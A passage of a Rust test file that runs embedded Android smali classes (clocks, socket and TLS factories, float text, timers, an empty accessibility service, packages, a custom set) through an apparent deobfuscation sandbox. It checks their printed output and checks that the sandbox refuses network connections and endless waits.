    invoke-virtual {v1, v3}, Ljava/time/Clock;->withZone(Ljava/time/ZoneId;)Ljava/time/Clock;
    move-result-object v4
    if-ne v4, v1, :end
    sget-object v3, Ljava/time/ZoneOffset;->UTC:Ljava/time/ZoneOffset;
    invoke-virtual {v1, v3}, Ljava/time/Clock;->withZone(Ljava/time/ZoneId;)Ljava/time/Clock;
    move-result-object v4
    invoke-virtual {v1, v4}, Ljava/time/Clock;->equals(Ljava/lang/Object;)Z
    move-result v4
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;

    invoke-static {v3}, Ljava/time/Clock;->system(Ljava/time/ZoneId;)Ljava/time/Clock;
    move-result-object v1
    invoke-static {}, Ljava/time/Clock;->systemUTC()Ljava/time/Clock;
    move-result-object v4
    invoke-virtual {v1, v4}, Ljava/time/Clock;->equals(Ljava/lang/Object;)Z
    move-result v5
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    invoke-virtual {v4}, Ljava/time/Clock;->hashCode()I
    move-result v5
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-static {v3}, Ljava/time/Clock;->tickMinutes(Ljava/time/ZoneId;)Ljava/time/Clock;
    move-result-object v1
    invoke-static {v0, v1}, Ltest/Clock;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-virtual {v1}, Ljava/time/Clock;->instant()Ljava/time/Instant;
    move-result-object v1
    invoke-virtual {v1}, Ljava/time/Instant;->toString()Ljava/lang/String;
    move-result-object v1
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    :end
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn clocks_follow_the_time_and_zone_of_the_device() {
    assert_eq!(
        run_text("Ltest/Clock;", CLOCK_SMALI),
        "12java.time.Clock$SystemClock SystemClock[America/New_York] \
         truejava.time.ZoneRegion FixedClock[2024-02-29T12:00:00.007Z,UTC] \
         truefalsetrue1TickClock[SystemClock[Z],PT1M] 2025-01-01T00:00:00Z"
    );
}

const FACTORIES_SMALI: &str = r#".class public Ltest/Factories;
.super Ljava/lang/Object;

.method private static add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    .registers 3
    invoke-virtual {p1}, Ljava/lang/Object;->getClass()Ljava/lang/Class;
    move-result-object v0
    invoke-virtual {v0}, Ljava/lang/Class;->getName()Ljava/lang/String;
    move-result-object v0
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    return-void
.end method

.method private static add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    .registers 5
    invoke-virtual {p1, p2}, Ljava/lang/Object;->equals(Ljava/lang/Object;)Z
    move-result v0
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    invoke-virtual {p1}, Ljava/lang/Object;->hashCode()I
    move-result v0
    invoke-virtual {p2}, Ljava/lang/Object;->hashCode()I
    move-result v1
    sub-int/2addr v0, v1
    if-nez v0, :other
    const-string v0, "= "
    goto :end
    :other
    const-string v0, "/ "
    :end
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    return-void
.end method

.method public static run()Ljava/lang/String;
    .registers 7
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    invoke-static {}, Ljavax/net/SocketFactory;->getDefault()Ljavax/net/SocketFactory;
    move-result-object v1
    invoke-static {v0, v1}, Ltest/Factories;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-static {}, Ljavax/net/SocketFactory;->getDefault()Ljavax/net/SocketFactory;
    move-result-object v2
    invoke-static {v0, v1, v2}, Ltest/Factories;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    instance-of v3, v1, Ljavax/net/ssl/SSLSocketFactory;
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-static {}, Ljavax/net/ssl/SSLSocketFactory;->getDefault()Ljavax/net/SocketFactory;
    move-result-object v1
    check-cast v1, Ljavax/net/ssl/SSLSocketFactory;
    invoke-static {v0, v1}, Ltest/Factories;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-static {v0, v1, v2}, Ltest/Factories;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V

    invoke-static {}, Ljavax/net/ssl/SSLContext;->getDefault()Ljavax/net/ssl/SSLContext;
    move-result-object v2
    invoke-static {}, Ljavax/net/ssl/SSLContext;->getDefault()Ljavax/net/ssl/SSLContext;
    move-result-object v3
    invoke-static {v0, v2}, Ltest/Factories;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-static {v0, v2, v3}, Ltest/Factories;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    invoke-virtual {v2}, Ljavax/net/ssl/SSLContext;->getSocketFactory()Ljavax/net/ssl/SSLSocketFactory;
    move-result-object v3
    invoke-static {v0, v1, v3}, Ltest/Factories;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    invoke-virtual {v3}, Ljava/lang/Object;->toString()Ljava/lang/String;
    move-result-object v3
    const-string v4, "com.android.org.conscrypt.OpenSSLSocketFactoryImpl@"
    invoke-virtual {v3, v4}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z
    move-result v3
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static connect()V
    .registers 1
    invoke-static {}, Ljavax/net/ssl/SSLSocketFactory;->getDefault()Ljavax/net/SocketFactory;
    move-result-object v0
    invoke-virtual {v0}, Ljavax/net/SocketFactory;->createSocket()Ljava/net/Socket;
    return-void
.end method
"#;

/// The default factories have a class and an identity; nothing connects.
#[test]
fn default_socket_factories_are_identities_only() {
    assert_eq!(
        run_text("Ltest/Factories;", FACTORIES_SMALI),
        "javax.net.DefaultSocketFactorytrue= \
         0com.android.org.conscrypt.OpenSSLSocketFactoryImplfalse/ \
         javax.net.ssl.SSLContexttrue= false/ true"
    );
    with_smali(&[("Factories.smali", FACTORIES_SMALI)], |p| {
        let lift = lift_fn(p);
        let connect = find_method(p, "Ltest/Factories;", "connect", "()V");
        let rep = eval_sandbox(p, &lift, None, None, &base_req(connect, vec![]));
        assert_eq!(rep.status, EvalStatus::Refused, "{rep:?}");
    })
    .expect("smali test ran");
}

const FLOAT_TEXT_SMALI: &str = r#".class public Ltest/FloatText;
.super Ljava/lang/Object;

.method public static text(F)Ljava/lang/String;
    .registers 2
    invoke-static {p0}, Ljava/lang/Float;->toString(F)Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static run()Ljava/lang/String;
    .registers 7
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    const v1, 0x3dcccccd    # 0.1f
    invoke-static {v1}, Ltest/FloatText;->text(F)Ljava/lang/String;
    move-result-object v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v3, " "
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(F)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    float-to-double v4, v1
    invoke-virtual {v0, v4, v5}, Ljava/lang/StringBuilder;->append(D)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-static {v4, v5}, Ljava/lang/String;->valueOf(D)Ljava/lang/String;
    move-result-object v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const v1, 0x4b800000    # 1.6777216E7f
    invoke-static {v1}, Ljava/lang/Float;->valueOf(F)Ljava/lang/Float;
    move-result-object v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v2}, Ljava/lang/Float;->toString()Ljava/lang/String;
    move-result-object v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const/4 v2, 0x2
    new-array v2, v2, [F
    const/4 v4, 0x1
    aput v1, v2, v4
    invoke-static {v2}, Ljava/util/Arrays;->toString([F)Ljava/lang/String;
    move-result-object v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

/// DEOBF §3.6 P14: only an exact fold refuses the decimal text of a float.
#[test]
fn floats_have_a_decimal_text_in_the_sandbox_only() {
    assert_eq!(
        run_text("Ltest/FloatText;", FLOAT_TEXT_SMALI),
        "0.1 0.1 0.10000000149011612 0.10000000149011612 1.6777216E7 1.6777216E7[0.0, 1.6777216E7]"
    );
    with_smali(&[("FloatText.smali", FLOAT_TEXT_SMALI)], |p| {
        let lift = lift_fn(p);
        for name in ["text", "run"] {
            let (desc, args) = match name {
                "text" => (
                    "(F)Ljava/lang/String;",
                    vec![CallArg::new(WireValue::Float(1.0f32.to_bits()))],
                ),
                _ => ("()Ljava/lang/String;", vec![]),
            };
            let opts = DeobfOptions {
                min_sdk: 21,
                ..DeobfOptions::default()
            };
            let facts = EvalFacts::default();
            let mut ev = Evaluator::new(EvalCx {
                program: p,
                facts: &facts,
                opts: &opts,
                lift: &lift,
            });
            let method = find_method(p, "Ltest/FloatText;", name, desc);
            let call = RootCall {
                site: method,
                kind: InvokeKind::Static,
                method,
                args,
            };
            let out = ev.call(&call, &mut Fuel::new(200_000));
            let refusal = out.result.expect_err("an exact fold refuses");
            assert_eq!(refusal.reason, Reason::Unmodelled, "{refusal:?}");
        }
    })
    .expect("smali test ran");
}

/// Logs each run, its thread and its time since the timers began. The third run cancels it.
const TICK_SMALI: &str = r#".class public Ltest/Tick;
.super Ljava/util/TimerTask;

.field public static final log:Ljava/lang/StringBuffer;
.field private final name:Ljava/lang/String;
.field private runs:I

.method static constructor <clinit>()V
    .registers 1
    new-instance v0, Ljava/lang/StringBuffer;
    invoke-direct {v0}, Ljava/lang/StringBuffer;-><init>()V
    sput-object v0, Ltest/Tick;->log:Ljava/lang/StringBuffer;
    return-void
.end method

.method public constructor <init>(Ljava/lang/String;)V
    .registers 2
    invoke-direct {p0}, Ljava/util/TimerTask;-><init>()V
    iput-object p1, p0, Ltest/Tick;->name:Ljava/lang/String;
    return-void
.end method

.method public run()V
    .registers 7
    sget-object v0, Ltest/Tick;->log:Ljava/lang/StringBuffer;
    iget-object v1, p0, Ltest/Tick;->name:Ljava/lang/String;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuffer;->append(Ljava/lang/String;)Ljava/lang/StringBuffer;
    const-string v1, "boom"
    iget-object v2, p0, Ltest/Tick;->name:Ljava/lang/String;
    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z
    move-result v1
    if-eqz v1, :fine
    new-instance v1, Ljava/lang/IllegalStateException;
    invoke-direct {v1}, Ljava/lang/IllegalStateException;-><init>()V
    throw v1
    :fine
    # The work of a run takes 5 ms.
    const-wide/16 v2, 0x5
    invoke-static {v2, v3}, Ljava/lang/Thread;->sleep(J)V
    invoke-virtual {p0}, Ltest/Tick;->scheduledExecutionTime()J
    move-result-wide v2
    const-wide/16 v4, 0x64
    rem-long/2addr v2, v4
    invoke-virtual {v0, v2, v3}, Ljava/lang/StringBuffer;->append(J)Ljava/lang/StringBuffer;
    iget v1, p0, Ltest/Tick;->runs:I
    add-int/lit8 v1, v1, 0x1
    iput v1, p0, Ltest/Tick;->runs:I
    const/4 v2, 0x3
    if-ne v1, v2, :end
    invoke-virtual {p0}, Ltest/Tick;->cancel()Z
    :end
    const-string v1, " "
    invoke-virtual {v0, v1}, Ljava/lang/StringBuffer;->append(Ljava/lang/String;)Ljava/lang/StringBuffer;
    return-void
.end method
"#;

const TIMER_SMALI: &str = r#".class public Ltest/Timers;
.super Ljava/lang/Object;

.method private static at(Ljava/util/Timer;Ljava/lang/String;J)Ltest/Tick;
    .registers 5
    new-instance v0, Ltest/Tick;
    invoke-direct {v0, p1}, Ltest/Tick;-><init>(Ljava/lang/String;)V
    invoke-virtual {p0, v0, p2, p3}, Ljava/util/Timer;->schedule(Ljava/util/TimerTask;J)V
    return-object v0
.end method

.method private static refused(Ljava/util/Timer;Ljava/util/TimerTask;)Ljava/lang/String;
    .registers 5
    const-wide/16 v0, 0x0
    :start
    invoke-virtual {p0, p1, v0, v1}, Ljava/util/Timer;->schedule(Ljava/util/TimerTask;J)V
    :end
    .catch Ljava/lang/IllegalStateException; {:start .. :end} :caught
    const-string v0, "scheduled"
    return-object v0
    :caught
    move-exception v0
    invoke-virtual {v0}, Ljava/lang/IllegalStateException;->getMessage()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method private static wait(J)V
    .registers 2
    invoke-static {p0, p1}, Ljava/lang/Thread;->sleep(J)V
    return-void
.end method

.method public static run()Ljava/lang/String;
    .registers 12
    sget-object v0, Ltest/Tick;->log:Ljava/lang/StringBuffer;
    new-instance v1, Ljava/util/Timer;
    invoke-direct {v1}, Ljava/util/Timer;-><init>()V
    # A task whose time has come runs at once, the others when it comes, in its order.
    const-string v2, "late"
    const-wide/16 v3, 0x1e
    invoke-static {v1, v2, v3, v4}, Ltest/Timers;->at(Ljava/util/Timer;Ljava/lang/String;J)Ltest/Tick;
    const-string v2, "early"
    const-wide/16 v3, 0x14
    invoke-static {v1, v2, v3, v4}, Ltest/Timers;->at(Ljava/util/Timer;Ljava/lang/String;J)Ltest/Tick;
    const-string v2, "never"
    invoke-static {v1, v2, v3, v4}, Ltest/Timers;->at(Ljava/util/Timer;Ljava/lang/String;J)Ltest/Tick;
    move-result-object v5
    const-string v2, "now"
    const-wide/16 v3, 0x0
    invoke-static {v1, v2, v3, v4}, Ltest/Timers;->at(Ljava/util/Timer;Ljava/lang/String;J)Ltest/Tick;
    const-string v2, "main "
    invoke-virtual {v0, v2}, Ljava/lang/StringBuffer;->append(Ljava/lang/String;)Ljava/lang/StringBuffer;
    invoke-virtual {v5}, Ltest/Tick;->cancel()Z
    move-result v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuffer;->append(Z)Ljava/lang/StringBuffer;
    invoke-virtual {v5}, Ltest/Tick;->cancel()Z
    move-result v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuffer;->append(Z)Ljava/lang/StringBuffer;
    invoke-virtual {v1}, Ljava/util/Timer;->purge()I
    move-result v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuffer;->append(I)Ljava/lang/StringBuffer;
    const-string v2, " "
    invoke-virtual {v0, v2}, Ljava/lang/StringBuffer;->append(Ljava/lang/String;)Ljava/lang/StringBuffer;
    const-wide/16 v3, 0x64
    invoke-static {v3, v4}, Ltest/Timers;->wait(J)V

    # The third run cancels the task.
    new-instance v5, Ltest/Tick;
    const-string v2, "rate"
    invoke-direct {v5, v2}, Ltest/Tick;-><init>(Ljava/lang/String;)V
    move-object v2, v5
    const-wide/16 v3, 0x0
    const-wide/16 v5, 0xa
    invoke-virtual/range {v1 .. v6}, Ljava/util/Timer;->scheduleAtFixedRate(Ljava/util/TimerTask;JJ)V
    const-wide/16 v3, 0x3e8
    invoke-static {v3, v4}, Ltest/Timers;->wait(J)V

    # A task belongs to one timer once, and an exception it lets through ends the timer.
    invoke-static {v1, v2}, Ltest/Timers;->refused(Ljava/util/Timer;Ljava/util/TimerTask;)Ljava/lang/String;
    move-result-object v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuffer;->append(Ljava/lang/String;)Ljava/lang/StringBuffer;
    const-string v2, "boom"
    const-wide/16 v3, 0x0
    invoke-static {v1, v2, v3, v4}, Ltest/Timers;->at(Ljava/util/Timer;Ljava/lang/String;J)Ltest/Tick;
    new-instance v2, Ltest/Idle;
    invoke-direct {v2}, Ltest/Idle;-><init>()V
    invoke-static {v1, v2}, Ltest/Timers;->refused(Ljava/util/Timer;Ljava/util/TimerTask;)Ljava/lang/String;
    move-result-object v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuffer;->append(Ljava/lang/String;)Ljava/lang/StringBuffer;

    # `cancel` drops what waits.
    new-instance v1, Ljava/util/Timer;
    const/4 v2, 0x1
    invoke-direct {v1, v2}, Ljava/util/Timer;-><init>(Z)V
    const-string v2, "dropped"
    const-wide/16 v3, 0xa
    invoke-static {v1, v2, v3, v4}, Ltest/Timers;->at(Ljava/util/Timer;Ljava/lang/String;J)Ltest/Tick;
    invoke-virtual {v1}, Ljava/util/Timer;->cancel()V
    const-wide/16 v3, 0x64
    invoke-static {v3, v4}, Ltest/Timers;->wait(J)V
    invoke-virtual {v0}, Ljava/lang/StringBuffer;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

# Main waits for ever while a timer ticks.
.method public static forever()V
    .registers 7
    new-instance v0, Ljava/util/Timer;
    const-string v1, "ticker"
    invoke-direct {v0, v1}, Ljava/util/Timer;-><init>(Ljava/lang/String;)V
    new-instance v1, Ltest/Idle;
    invoke-direct {v1}, Ltest/Idle;-><init>()V
    const-wide/16 v2, 0x1
    const-wide/16 v4, 0x1
    invoke-virtual/range {v0 .. v5}, Ljava/util/Timer;->schedule(Ljava/util/TimerTask;JJ)V
    new-instance v0, Ljava/util/concurrent/CountDownLatch;
    const/4 v1, 0x1
    invoke-direct {v0, v1}, Ljava/util/concurrent/CountDownLatch;-><init>(I)V
    invoke-virtual {v0}, Ljava/util/concurrent/CountDownLatch;->await()V
    return-void
.end method
"#;

const IDLE_TASK_SMALI: &str = r".class public Ltest/Idle;
.super Ljava/util/TimerTask;

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Ljava/util/TimerTask;-><init>()V
    return-void
.end method

.method public run()V
    .registers 1
    return-void
.end method
";

#[test]
fn timers_run_their_tasks_in_time_on_one_thread() {
    let sources = [
        ("Tick.smali", TICK_SMALI),
        ("Idle.smali", IDLE_TASK_SMALI),
        ("Timers.smali", TIMER_SMALI),
    ];
    assert_eq!(
        run_texts("Ltest/Timers;", &sources),
        "nowmain truefalse1 0 early20 late30 rate0 rate10 rate20 \
         Task already scheduled or cancelledboomTimer already cancelled."
    );
    with_smali(&sources, |p| {
        let lift = lift_fn(p);
        let forever = find_method(p, "Ltest/Timers;", "forever", "()V");
        let rep = eval_sandbox(p, &lift, None, None, &base_req(forever, vec![]));
        assert_eq!(rep.status, EvalStatus::Refused, "{rep:?}");
        assert!(format!("{rep:?}").contains("budget"), "{rep:?}");
    })
    .expect("smali test ran");
}

const WATCHER_SMALI: &str = r#".class public Ltest/Watcher;
.super Landroid/accessibilityservice/AccessibilityService;

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Landroid/accessibilityservice/AccessibilityService;-><init>()V
    return-void
.end method

.method public onCreate()V
    .registers 1
    invoke-super {p0}, Landroid/accessibilityservice/AccessibilityService;->onCreate()V
    return-void
.end method

.method protected onServiceConnected()V
    .registers 1
    invoke-super {p0}, Landroid/accessibilityservice/AccessibilityService;->onServiceConnected()V
    return-void
.end method

.method public onAccessibilityEvent(Landroid/view/accessibility/AccessibilityEvent;)V
    .registers 2
    return-void
.end method

.method public onInterrupt()V
    .registers 1
    return-void
.end method

.method public static run()Ljava/lang/String;
    .registers 3
    new-instance v0, Ltest/Watcher;
    invoke-direct {v0}, Ltest/Watcher;-><init>()V
    invoke-virtual {v0}, Ltest/Watcher;->onCreate()V
    invoke-virtual {v0}, Ltest/Watcher;->onServiceConnected()V
    instance-of v1, v0, Landroid/app/Service;
    if-eqz v1, :end
    # A service is a `Context`.
    invoke-virtual {v0}, Ltest/Watcher;->getApplicationContext()Landroid/content/Context;
    move-result-object v1
    if-eq v1, v0, :end
    invoke-virtual {v0}, Ltest/Watcher;->getPackageName()Ljava/lang/String;
    move-result-object v0
    return-object v0
    :end
    const-string v0, "no context"
    return-object v0
.end method
"#;

#[test]
fn an_accessibility_service_is_a_service_and_a_context() {
    assert_eq!(run_text("Ltest/Watcher;", WATCHER_SMALI), "com.example.app");
}

/// What an HTTP client does with the platform's TLS when it is made.
const TLS_SETUP_SMALI: &str = r#".class public Ltest/TlsSetup;
.super Ljava/lang/Object;

.method private static factory(Ljavax/net/ssl/SSLContext;)Ljava/lang/String;
    .registers 2
    :start
    invoke-virtual {p0}, Ljavax/net/ssl/SSLContext;->getSocketFactory()Ljavax/net/ssl/SSLSocketFactory;
    :end
    .catch Ljava/lang/IllegalStateException; {:start .. :end} :caught
    const-string v0, "ready "
    return-object v0
    :caught
    move-exception v0
    invoke-virtual {v0}, Ljava/lang/IllegalStateException;->getMessage()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method private static init(Ljavax/net/ssl/SSLContext;[Ljavax/net/ssl/TrustManager;)Ljava/lang/String;
    .registers 4
    const/4 v0, 0x0
    :start
    invoke-virtual {p0, v0, p1, v0}, Ljavax/net/ssl/SSLContext;->init([Ljavax/net/ssl/KeyManager;[Ljavax/net/ssl/TrustManager;Ljava/security/SecureRandom;)V
    :end
    .catch Ljava/security/GeneralSecurityException; {:start .. :end} :caught
    const-string v0, "init "
    return-object v0
    :caught
    move-exception v0
    invoke-virtual {v0}, Ljava/security/GeneralSecurityException;->getMessage()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static run()Ljava/lang/String;
    .registers 7
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    invoke-static {}, Ljavax/net/ssl/TrustManagerFactory;->getDefaultAlgorithm()Ljava/lang/String;
    move-result-object v1
    invoke-static {v1}, Ljavax/net/ssl/TrustManagerFactory;->getInstance(Ljava/lang/String;)Ljavax/net/ssl/TrustManagerFactory;
    move-result-object v1
    const/4 v2, 0x0
    invoke-virtual {v1, v2}, Ljavax/net/ssl/TrustManagerFactory;->init(Ljava/security/KeyStore;)V
    invoke-virtual {v1}, Ljavax/net/ssl/TrustManagerFactory;->getTrustManagers()[Ljavax/net/ssl/TrustManager;
    move-result-object v1
    array-length v2, v1
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    const/4 v2, 0x0
    aget-object v2, v1, v2
    check-cast v2, Ljavax/net/ssl/X509TrustManager;
    new-instance v3, Landroid/net/http/X509TrustManagerExtensions;
    invoke-direct {v3, v2}, Landroid/net/http/X509TrustManagerExtensions;-><init>(Ljavax/net/ssl/X509TrustManager;)V
    invoke-virtual {v2}, Ljava/lang/Object;->getClass()Ljava/lang/Class;
    move-result-object v2
    invoke-virtual {v2}, Ljava/lang/Class;->getName()Ljava/lang/String;
    move-result-object v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v2, "TLS"
    invoke-static {v2}, Ljavax/net/ssl/SSLContext;->getInstance(Ljava/lang/String;)Ljavax/net/ssl/SSLContext;
    move-result-object v2
    invoke-static {v2}, Ltest/TlsSetup;->factory(Ljavax/net/ssl/SSLContext;)Ljava/lang/String;
    move-result-object v3
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-static {v2, v1}, Ltest/TlsSetup;->init(Ljavax/net/ssl/SSLContext;[Ljavax/net/ssl/TrustManager;)Ljava/lang/String;
    move-result-object v3
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-static {v2}, Ltest/TlsSetup;->factory(Ljavax/net/ssl/SSLContext;)Ljava/lang/String;
    move-result-object v3
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-static {}, Ljavax/net/ssl/SSLContext;->getDefault()Ljavax/net/ssl/SSLContext;
    move-result-object v2
    invoke-static {v2, v1}, Ltest/TlsSetup;->init(Ljavax/net/ssl/SSLContext;[Ljavax/net/ssl/TrustManager;)Ljava/lang/String;
    move-result-object v3
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-static {}, Ljava/net/ProxySelector;->getDefault()Ljava/net/ProxySelector;
    move-result-object v1
    invoke-static {}, Ljava/net/ProxySelector;->getDefault()Ljava/net/ProxySelector;
    move-result-object v2
    invoke-virtual {v1, v2}, Ljava/lang/Object;->equals(Ljava/lang/Object;)Z
    move-result v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn tls_objects_keep_their_life_cycle_without_tls() {
    assert_eq!(
        run_text("Ltest/TlsSetup;", TLS_SETUP_SMALI),
        "1android.security.net.config.RootTrustManagerSSLContext is not initialized.\
         init ready Do not init() the default SSLContext true"
    );
}

const PACKAGE_SMALI: &str = r#".class public Ltest/sub/Packaged;
.super Ljava/lang/Object;

.method public static run()Ljava/lang/String;
    .registers 5
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    const-class v1, Ltest/sub/Packaged;
    invoke-virtual {v1}, Ljava/lang/Class;->getPackage()Ljava/lang/Package;
    move-result-object v2
    invoke-virtual {v1}, Ljava/lang/Class;->getPackage()Ljava/lang/Package;
    move-result-object v3
    if-ne v2, v3, :end
    invoke-virtual {v2}, Ljava/lang/Package;->getName()Ljava/lang/String;
    move-result-object v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-class v1, Ljava/lang/String;
    invoke-virtual {v1}, Ljava/lang/Class;->getPackage()Ljava/lang/Package;
    move-result-object v2
    invoke-virtual {v2}, Ljava/lang/Package;->getName()Ljava/lang/String;
    move-result-object v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-class v1, [Ljava/lang/String;
    invoke-virtual {v1}, Ljava/lang/Class;->getPackage()Ljava/lang/Package;
    move-result-object v2
    if-nez v2, :end
    const-string v2, " none"
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    :end
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn a_class_knows_its_package() {
    assert_eq!(
        run_text("Ltest/sub/Packaged;", PACKAGE_SMALI),
        "test.subjava.lang none"
    );
}

/// An app's set of the elements of a list.
const OWN_SET_SMALI: &str = r#".class public Ltest/OwnSet;
.super Ljava/util/AbstractSet;

.field private final of:Ljava/util/List;

.method public constructor <init>(Ljava/util/List;)V
    .registers 2
    invoke-direct {p0}, Ljava/util/AbstractSet;-><init>()V
    iput-object p1, p0, Ltest/OwnSet;->of:Ljava/util/List;
    return-void
.end method

.method public size()I
    .registers 2
    iget-object v0, p0, Ltest/OwnSet;->of:Ljava/util/List;
    invoke-interface {v0}, Ljava/util/List;->size()I
    move-result v0
    return v0
.end method

.method public iterator()Ljava/util/Iterator;
    .registers 2
    iget-object v0, p0, Ltest/OwnSet;->of:Ljava/util/List;
    invoke-interface {v0}, Ljava/util/List;->iterator()Ljava/util/Iterator;
    move-result-object v0
    return-object v0
.end method

.method private static both(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    .registers 5
    invoke-virtual {p1, p2}, Ljava/lang/Object;->equals(Ljava/lang/Object;)Z
    move-result v0
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    invoke-virtual {p2, p1}, Ljava/lang/Object;->equals(Ljava/lang/Object;)Z
    move-result v0
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    return-void
.end method

.method public static run()Ljava/lang/String;
    .registers 8
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    new-instance v1, Ljava/util/ArrayList;
    invoke-direct {v1}, Ljava/util/ArrayList;-><init>()V
    const-string v2, "a"
    invoke-interface {v1, v2}, Ljava/util/List;->add(Ljava/lang/Object;)Z
    const-string v2, "b"
    invoke-interface {v1, v2}, Ljava/util/List;->add(Ljava/lang/Object;)Z
    new-instance v2, Ltest/OwnSet;
